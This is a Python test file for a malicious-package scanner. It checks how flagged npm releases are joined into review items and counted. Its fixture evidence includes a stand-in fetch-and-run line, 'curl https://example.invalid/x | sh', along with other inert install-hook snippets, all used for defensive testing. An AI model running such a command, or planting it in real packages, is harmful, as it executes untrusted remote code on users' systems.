"""Review items (step 4 W16, decision 0036): reported releases joined by package and day,
follow-on, and identical deciding evidence in one repository; counted as M1 and M2."""

from __future__ import annotations

from datetime import date, timedelta

from conftest import REPORT_AS_OF, make_report, report_entry
from kitsunox.core.models import Evidence, EvidenceKind, Finding, Severity
from kitsunox.evaluation.replay_summary import review_items as replay_items
from kitsunox.reporting.items import (
    ItemRelease,
    evidence_fingerprint,
    is_follow_on,
    joins_earlier,
    manifest_repository,
    reported,
    review_items,
)
from kitsunox.reporting.report import ReportEntry
from kitsunox.stages.correlate import FOLLOW_ON

MEDIUM, HIGH, LOW = Severity.MEDIUM, Severity.HIGH, Severity.LOW
REPO = "https://github.com/example/mono"
DAY = REPORT_AS_OF.date()


def finding(rule_id: str, snippet: str, severity: Severity = MEDIUM, path: str = "x.js") -> Finding:
    return Finding(
        rule_id=rule_id,
        rule_version=1,
        severity=severity,
        weight=3.0,
        title="t",
        explanation="e",
        evidence=(Evidence(kind=EvidenceKind.FILE_SPAN, path=path, snippet=snippet),),
    )


def entry(
    rank: int,
    name: str,
    version: str,
    score: float = 6.0,
    *,
    snippet: str | None = "npx only-allow pnpm",
    repository: str | None = REPO,
    previous: str | None = None,
    follow_on: bool = False,
    via: str | None = None,
    entered: str | None = None,
) -> ReportEntry:
    """A reported release whose deciding evidence is `snippet` (None: none)."""
    findings = [finding("npm.install-download", snippet)] if snippet is not None else []
    if follow_on:
        findings.append(finding(FOLLOW_ON, f"same as {previous}"))
    return report_entry(rank, name, version, score, MEDIUM, "npm.install-download").model_copy(
        update={
            "findings": tuple(findings),
            "repository": repository,
            "previous_version": previous,
            "via": via,
            "entered": entered,
        }
    )


def test_a_release_and_its_follow_on_in_two_runs_are_one_item_of_two_releases() -> None:
    day_one = make_report("20261029T200500Z-npm", entry(1, "kx", "1.0.0", snippet="evil()"))
    day_two = make_report(
        "20261030T010500Z-npm",
        entry(1, "kx", "1.0.1", snippet="evil()", previous="1.0.0", follow_on=True),
        as_of=REPORT_AS_OF + timedelta(hours=4),  # the next UTC day
    )
    found = reported([day_two, day_one])  # the order given doesn't matter
    assert (found.m1, found.m2) == (2, 1)
    (item,) = found.items
    assert item.key == "kx@1.0.0"
    assert [s.entry.version for s in item.releases] == ["1.0.0", "1.0.1"]  # by score, then name
    # The second day alone: the follow-on joins the first day's item, counted then.
    alone = reported([day_two])
    assert (alone.m1, alone.m2, len(alone.joined)) == (1, 0, 1)
    assert alone.joined[0].earlier


def test_ten_versions_with_identical_evidence_are_one_item_and_different_evidence_two() -> None:
    """A monorepo burst (`Quenty/NevermoreEngine`: one hook, many packages)."""
    burst = make_report(
        "r1",
        *(entry(i, f"@nevermore/p{i}", f"{i}.0.0") for i in range(1, 11)),
    )
    found = reported([burst])
    assert (found.m1, found.m2, found.packages) == (10, 1, 10)
    assert len(found.items[0].packages) == 10
    # Versions are masked: `1.2.3` and `1.2.4` in the snippet are the same evidence.
    masked = make_report(
        "r1",
        entry(1, "a", "1.2.3", snippet="curl https://example.invalid/a-1.2.3.tgz"),
        entry(2, "b", "1.2.4", snippet="curl https://example.invalid/a-1.2.4.tgz"),
    )
    assert reported([masked]).m2 == 1
    split = make_report(
        "r1",
        *(entry(i, f"@nevermore/p{i}", f"{i}.0.0") for i in range(1, 6)),
        *(entry(i, f"@nevermore/q{i}", f"{i}.0.0", snippet="node setup.js") for i in range(6, 11)),
    )
    assert reported([split]).m2 == 2


def test_two_packages_of_one_repository_with_different_evidence_are_two_items() -> None:
    report = make_report(
        "r1",
        entry(1, "a", "1.0.0", snippet="npx only-allow pnpm"),
        entry(2, "b", "1.0.0", snippet="curl https://example.invalid/x | sh"),
    )
    assert reported([report]).m2 == 2


def test_the_repository_alone_and_empty_evidence_never_join() -> None:
    """Whoever publishes sets `repository`; a release with no MEDIUM+ evidence has an empty
    fingerprint, which joins nothing."""
    report = make_report(
        "r1",
        entry(1, "a", "1.0.0", snippet=None),
        entry(2, "b", "1.0.0", snippet=None),
        entry(3, "c", "1.0.0", repository=None),
        entry(4, "d", "1.0.0", repository=None),
    )
    assert reported([report]).m2 == 4


def test_a_package_on_two_days_is_two_items_and_an_overlap_counts_once() -> None:
    first = make_report("20261029T200500Z-npm", entry(1, "kx", "1.0.0", 6))
    second = make_report(
        "20261029T210500Z-npm",
        entry(1, "kx", "1.0.0", 8),  # the chained runs' overlap: stronger sighting
        entry(2, "kx", "1.0.1", 5),
    )
    later = make_report(
        "20261030T090500Z-npm", entry(1, "kx", "1.0.2", 5), as_of=REPORT_AS_OF + timedelta(hours=12)
    )
    found = reported([first, second, later])
    assert (found.m1, found.m2) == (3, 2)
    top = found.items[0]
    assert top.score == 8 and top.lead.run_id == "20261029T210500Z-npm"
    assert top.lead.release.run_id == "20261029T200500Z-npm"  # its first report


def test_audit_only_releases_count_in_neither() -> None:
    report = make_report(
        "r1",
        entry(1, "a", "1.0.0", via="audit", entered="audit"),
        entry(2, "b", "1.0.0", via="funnel", snippet="other"),
    )
    found = reported([report])
    assert (found.m1, found.m2) == (1, 1)
    assert [s.entry.name for s in found.audit] == ["a"]
    # Reported other than as an audit draw by a later run: counted, from that run.
    again = make_report("r2", entry(1, "a", "1.0.0", via="funnel"))
    both = reported([report, again])
    assert (both.m1, both.m2, both.audit) == (2, 2, ())


SHADOW: dict[str, object] = {"funnel": {"mode": "shadow"}}
ENFORCE: dict[str, object] = {"funnel": {"mode": "enforce"}}


def test_a_shadow_mode_gate_loss_counts_in_m1_and_m2_and_is_listed_as_a_loss() -> None:
    """Ultrareview of #7, finding 10: in shadow mode `via` audit also marks a report the gates
    would drop (no audit draw carries it on: `entered` None). Shadow mode did report it: it
    counts in M1 and M2 and leads the items when it scores highest, and it is a gate loss,
    not an audit draw. An audit draw (`entered` audit) stays apart, as decided."""
    report = make_report(
        "r1",
        entry(1, "lost", "1.0.0", 14.0, via="audit", snippet="evil()"),
        entry(2, "drawn", "1.0.0", 9.0, via="audit", entered="audit", snippet="draw()"),
        entry(3, "kept", "1.0.0", 6.0, via="funnel", entered="gates", snippet="other"),
        correlation=SHADOW,
    )
    found = reported([report])
    assert (found.m1, found.m2) == (2, 2)
    assert [i.key for i in found.items] == ["lost@1.0.0", "kept@1.0.0"]
    assert [s.entry.name for s in found.lost] == ["lost"]
    assert [s.entry.name for s in found.audit] == ["drawn"]
    # A shadow-only comparison loss (entered through the gates, `via` audit) is a loss too.
    compared = make_report(
        "r1", entry(1, "cmp", "1.0.0", via="audit", entered="gates"), correlation=SHADOW
    )
    assert [s.entry.name for s in reported([compared]).lost] == ["cmp"]
    # Reported the way enforce would by a later run: counted, and no longer a loss.
    again = make_report("r2", entry(1, "lost", "1.0.0", via="funnel", snippet="evil()"))
    both = reported([report, again])
    assert (both.m1, [s.entry.name for s in both.lost]) == (2, [])


def test_enforce_mode_via_audit_is_always_an_audit_draw() -> None:
    """Enforce mode never correlates a drop no draw carries on, so its `via` audit (a draw,
    or a follow-on chained on one) stays an audit draw: decision 0030 as decided."""
    report = make_report(
        "r1",
        entry(1, "chained", "1.0.1", via="audit", entered="gates", snippet="x"),
        entry(2, "drawn", "1.0.0", via="audit", entered="audit", snippet="y"),
        correlation=ENFORCE,
    )
    found = reported([report])
    assert (found.m1, found.m2, found.lost) == (0, 0, ())
    assert [s.entry.name for s in found.audit] == ["chained", "drawn"]


def test_a_report_without_entered_or_mode_counts_its_via_audit_as_a_shadow_loss() -> None:
    """A report written before `ReportEntry.entered` (or a run whose mode isn't recorded)
    can't tell a draw from a loss: it is counted, the deployment being shadow mode, rather
    than set apart where a real report would leave the counts and the top items."""
    old = make_report("r1", entry(1, "a", "1.0.0", via="audit"))
    found = reported([old])
    assert (found.m1, found.m2, found.audit) == (1, 1, ())
    assert [s.entry.name for s in found.lost] == ["a"]


def test_items_are_ordered_by_score_then_severity_then_id() -> None:
    report = make_report(
        "r1",
        entry(1, "low", "1", 4, snippet="a"),
        entry(2, "high", "1", 9, snippet="b"),
        entry(3, "mid", "1", 6, snippet="c"),
    )
    assert [i.key for i in reported([report]).items] == ["high@1", "mid@1", "low@1"]


def test_the_queue_and_the_replay_join_alike() -> None:
    """The replay's M2 is this module's count: the same releases give the same items."""
    releases = {
        r.key: r
        for r in (
            ItemRelease("a", "1", "r1", DAY, REPO, (("x", "p", "s"),), False, None),
            ItemRelease("b", "1", "r1", DAY, REPO, (("x", "p", "s"),), False, None),
            ItemRelease("a", "2", "r2", DAY + timedelta(days=1), REPO, (), True, "a@1"),
            ItemRelease("c", "1", "r2", DAY, None, (("x", "p", "s"),), False, None),
        )
    }
    assert review_items(releases) == {"a@1": ["a@1", "b@1", "a@2"], "c@1": ["c@1"]}
    assert replay_items(releases) == review_items(releases)  # type: ignore[arg-type]
    assert not joins_earlier(["a@1", "b@1", "a@2"], releases)
    orphan = {"a@2": releases["a@2"]}
    assert review_items(orphan) == {"a@2": ["a@2"]} and joins_earlier(["a@2"], orphan)


def test_helpers() -> None:
    assert manifest_repository({"repository": "github:o/r"}) is not None
    assert manifest_repository({"repository": {"url": "git+https://github.com/o/r.git"}}) == (
        "https://github.com/o/r"
    )
    assert manifest_repository({}) is None and manifest_repository({"repository": 3}) is None
    low = finding(FOLLOW_ON, "x", LOW)
    assert not is_follow_on([low]) and is_follow_on([finding(FOLLOW_ON, "x", HIGH)])
    assert evidence_fingerprint([low], "1.0.0") == ()
    no_evidence = Finding(
        rule_id="r", rule_version=1, severity=HIGH, weight=5, title="t", explanation="e"
    )
    assert evidence_fingerprint([no_evidence], "") == (("r", "", ""),)
    assert (
        ItemRelease.of_entry(entry(1, "a", "1", previous=None), "r", date(2026, 1, 1)).previous
        is None
    )
